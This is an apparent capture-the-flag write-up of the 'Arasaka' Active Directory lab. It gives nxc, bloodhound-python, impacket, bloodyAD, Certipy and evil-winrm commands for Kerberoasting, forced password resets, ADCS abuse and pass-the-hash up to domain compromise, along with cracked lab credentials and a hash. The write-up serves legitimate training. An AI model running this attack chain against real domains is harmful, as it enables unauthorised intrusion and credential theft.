# **ARASAKA AD HSM (EASY)**

## Enumeration

```bash 
nmap -sC -sV -A 10.1.248.7 -T4 
```

```bash
xypher@kali:~$ nmap -sC -sV -A 10.1.248.7 -T4 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-15 07:08 -0500
Nmap scan report for DC01.hacksmarter.local (10.1.248.7)
Host is up (0.27s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-15 12:09:02Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
|_ssl-date: TLS randomness does not represent time
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
|_ssl-date: TLS randomness does not represent time
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-15T12:10:02+00:00
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Not valid before: 2026-12-09T15:57:15
|_Not valid after:  2027-06-10T15:57:15
|_ssl-date: 2026-12-15T12:10:21+00:00; 0s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-15T12:10:04
|_  start_date: N/A

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   272.46 ms 10.200.0.1
2   ...
3   274.08 ms DC01.hacksmarter.local (10.1.248.7)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 103.28 seconds
```


```bash
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --shares 
```

<img width="1757" height="235" alt="image" src="https://github.com/user-attachments/assets/d51ea58a-81b8-4f33-9f74-4bc8057d0b4e" />



```bash
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --users
```

<img width="1887" height="430" alt="image" src="https://github.com/user-attachments/assets/024c00b1-62db-4c87-a267-d19eab223182" />


## This will pull up the domain names for each ip so u can put them to host file'

```bash
nxc smb 10.10.10.10 -u 'faraday' -p 'hacksmarter123' --generate-hosts-file host.txt
```

## Collecting bloodhound loot 

```bash
nxc ldap 10.10.10.10 -u 'faraday' -p 'hacksmarter' --bloodhound --collection All --dns-server 10.10.10.10 
```

## nxc doesn't works so i switched to bloodhound-python you can use other tools like rust-hound.

```bash
bloodhound-python -d hacksmarter.local -u 'faraday' -p 'hacksmarter123' -ns 10.1.248.7 -c All --zip
```

## Blood hound Analysis

## In blood hound use the all domains in cypher queries  to see who are the admins

**High privilege domains** admins

<img width="1107" height="595" alt="image" src="https://github.com/user-attachments/assets/9d468fe5-2c74-4cf2-beec-3b2bf1bbd58a" />



**Kerberoastable users** 

<img width="1117" height="292" alt="image" src="https://github.com/user-attachments/assets/5a9c1fc9-6431-4daf-a924-000d95d96d79" />


### **Accessing** **ALT.SVC**

**kerberoasting**

```bash
nxc smb 10.10.10.10 -u 'faraday' -p 'hacksmarter' --kerberoasting output.txt
```

<img width="1897" height="385" alt="image" src="https://github.com/user-attachments/assets/e8c50d66-5446-4bc6-b19d-fbb45b57aa9f" />



## IF nxc doesn't work use impacket-GetusersSPNs  

```bash
impacket-GetusersSPNs 'hacksmarter.local'/'faraday':'hacksmarter123' -dc-ip 10.10.10.10 -request
```

## **Cracking the hash**

```bash
alt.svc:babygirl1
```

<img width="1005" height="727" alt="image" src="https://github.com/user-attachments/assets/3634fe18-091b-4dc6-9657-25c9ed40c15d" />


<img width="1453" height="793" alt="image" src="https://github.com/user-attachments/assets/cdf028f0-b73e-45de-8de6-0c6022a7d90f" />


## Enumerating shared folders and there access permission

<img width="1437" height="271" alt="image" src="https://github.com/user-attachments/assets/7edb86b3-4e09-4035-9143-6cd56c99854e" />


## Out-bound object controls of ALT.SVC blood-hound graph

<img width="1012" height="580" alt="image" src="https://github.com/user-attachments/assets/00de713d-19ef-4521-bdf0-d255485041db" />


## **YORINOBU Compromised** using generic all access 

```bash
bloodyad -u 'alt.svc' -p 'babygirl1' -d hacksmarter.local -i 10.1.248.7 set password 'YORINOBU' 'pwned123!'

[+] Password changed successfully!

```

```bash
Username = YORINOBU
Password = pwned123!
```

<img width="1569" height="247" alt="image" src="https://github.com/user-attachments/assets/db935eae-3d50-4b7c-9134-4e6c246b833f" />


## **Members of YORINOBU**

<img width="1015" height="553" alt="image" src="https://github.com/user-attachments/assets/015845da-91fa-40b7-960f-99e55ddae724" />


## Since YORINOBU has RD we will try evil-rm to connect to RD using evil-winrm 

```bash
evil-winrm -i 10.1.248.7 -u 'YORINOBU' -p 'pwned123!'
```

<img width="1023" height="264" alt="image" src="https://github.com/user-attachments/assets/6a504780-a3a1-4443-9867-506ad36db7e5" />

## we got the access to the user 

## Admin access blocked 

<img width="1270" height="214" alt="image" src="https://github.com/user-attachments/assets/07f11850-438f-4fe6-bb0c-64e1714d7a83" />


## Since we have generic write access to SOULKILLER.SVC we can perform targeted kerberoasting attack

<img width="887" height="190" alt="image" src="https://github.com/user-attachments/assets/6546aea5-7942-422c-9084-ef9c89c221d0" />


```bash
nxc ldap hacksmarter.local -u 'YORINOBU' -p 'pwned123!' --kerberoasting TKoutput.txt --targeted-kerberoast "SOULKILLER.SVC"
```

## Obtained the hash of SOULKILLER.SVC

<img width="1325" height="554" alt="image" src="https://github.com/user-attachments/assets/8a6fd6d6-121e-4d80-ab4d-f9838484e028" />


## Cracking the HASH with HASHCAT

<img width="1090" height="650" alt="image" src="https://github.com/user-attachments/assets/85ff4bf7-d001-446c-83e6-c40e6be66271" />


<img width="1212" height="700" alt="image" src="https://github.com/user-attachments/assets/010a7d89-0528-437e-b7ca-84bcb71493fc" />


## shares of SOULKILLER.SVC

<img width="1313" height="256" alt="image" src="https://github.com/user-attachments/assets/b7e4c3de-8042-4e94-a4f0-e30295be06ca" />



## **SOULKILLER.SVC Compromised** 

```bash
username = SOULKILLER.SVC
Password = MYpassword123#
```

## Outbound object controls of SOULKILLER.SVC

<img width="964" height="543" alt="image" src="https://github.com/user-attachments/assets/0fb64f07-6d42-4e46-aa61-ffe9e14c4b64" />


## Active Directory Certificate Services (ADCS)

<img width="1685" height="930" alt="image" src="https://github.com/user-attachments/assets/c1795550-3f68-444f-b24c-9821e7cad39d" />

<img width="1644" height="571" alt="image" src="https://github.com/user-attachments/assets/b35c0a9e-ba05-44fb-ab52-68c9a4cd4aaf" />


## I used Netexec but it doesn't worked for me so i used Certipy-ad

<img width="1430" height="308" alt="image" src="https://github.com/user-attachments/assets/ce9cf5b9-4d6c-4f34-b8e4-294a2bba22af" />


## Auth Certipy

<img width="1191" height="291" alt="image" src="https://github.com/user-attachments/assets/88e1ff59-83eb-47bc-a6a8-d285d4a29b62" />



## Full domain compromised 

## Passing the hash to access to the flag (make sure to pass the NTLM hash)

```bash
evil-winrm -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133' -i dc01.hacksmarter.local
```

<img width="1328" height="167" alt="image" src="https://github.com/user-attachments/assets/2699bd2a-8b08-4976-8dcd-010605d391d7" />


<img width="694" height="261" alt="image" src="https://github.com/user-attachments/assets/5e66ecf9-5456-48ff-8439-47cc9b168752" />


# Machine done 

